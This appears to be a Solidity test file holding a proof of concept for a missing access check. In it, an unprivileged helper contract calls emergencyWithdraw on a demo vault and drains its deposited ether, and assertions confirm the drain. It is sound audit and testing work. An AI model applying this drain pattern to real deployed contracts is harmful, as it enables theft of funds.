// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {VaultDemo} from "../src/VaultDemo.sol";
import {TestBase} from "../test/TestBase.sol";

contract UnprivilegedCaller {
    function attack(VaultDemo vault) external {
        vault.emergencyWithdraw();
    }

    receive() external payable {}
}

contract AccessControlPoC is TestBase {
    function testUnprivilegedCallerCanWithdrawVaultFunds() external {
        vm.deal(address(this), 1 ether);
        VaultDemo vault = new VaultDemo();
        vault.deposit{value: 1 ether}();

        UnprivilegedCaller attacker = new UnprivilegedCaller();
        attacker.attack(vault);

        assertEq(address(vault).balance, 0);
        assertEq(address(attacker).balance, 1 ether);
    }
}
